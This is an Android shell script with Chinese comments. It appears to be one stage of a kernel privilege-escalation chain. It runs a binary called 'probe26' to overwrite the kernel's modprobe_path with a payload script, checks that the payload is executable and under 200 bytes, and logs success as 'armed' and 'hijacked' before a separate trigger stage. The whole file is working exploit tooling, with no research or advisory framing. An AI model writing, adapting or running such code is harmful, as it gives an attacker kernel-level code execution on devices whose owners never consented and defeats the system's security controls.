#!/system/bin/sh
# SPDX-License-Identifier: MIT
PATH=/system/bin:/system/xbin:/sbin${PATH:+:$PATH}
export PATH

SCRIPT_PATH=$0
SCRIPT_DIR=$(cd "$(dirname "$SCRIPT_PATH")" 2>/dev/null && pwd -P)
. "${SCRIPT_DIR}/../0.vars_functions/prefabricate.sh"

check_pre() {
  [ -n "${SELF_ROOT:-}" ] || {
    log_cat error "脚本根未确定（SELF_ROOT 空）"
    return 1
  }
  [ -x "$PROBE" ] || {
    log_cat error "probe26 缺失或不可执行：$PROBE"
    return 1
  }
  # probe26 对 payload 做 access(X_OK) 检查：脚本必须有 exec 位
  [ -x "$PAYLOAD" ] || {
    log_cat error "内核入口缺失或不可执行（需 exec 位）：$PAYLOAD"
    return 1
  }
  [ "$n" -le 200 ] || {
    log_cat error "载荷${n}B 超限（>200），缩短部署路径"
    return 1
  }
  return 0
}

arm() {
  local rc
  log_cat info "武装 modprobe_path ← ${PAYLOAD}（${n}B）"
  log_cat info "probe 日志 → ${PROBE_LOG}"
  "$PROBE" -p "$PAYLOAD" -L "$PROBE_LOG" -y -q
  rc=$?
  if [ "$rc" -ne 0 ]; then
    log_cat error "劫持失败 rc=${rc}（详见 ${PROBE_LOG}）"
    return 1
  fi
  log_cat info "已武装，允许进入 2.trigger_kernel"
  return 0
}

main() {
  PAYLOAD="$SELF_ROOT/main/scripts/kernel_exec/main.sh"
  PROBE="$SELF_ROOT/main/bins/probe26"
  PROBE_LOG="${LOG_DIR}/probe26.log"

  [ -n "${SELF_ROOT:-}" ] || {
    log_cat error "脚本根未确定（SELF_ROOT 空）"
    exit 1
  }
  n=$(printf '%s' "$PAYLOAD" | wc -c)

  if ! check_pre; then exit 1; fi
  if ! arm; then exit 1; fi
  exit 0
}

main "$@"
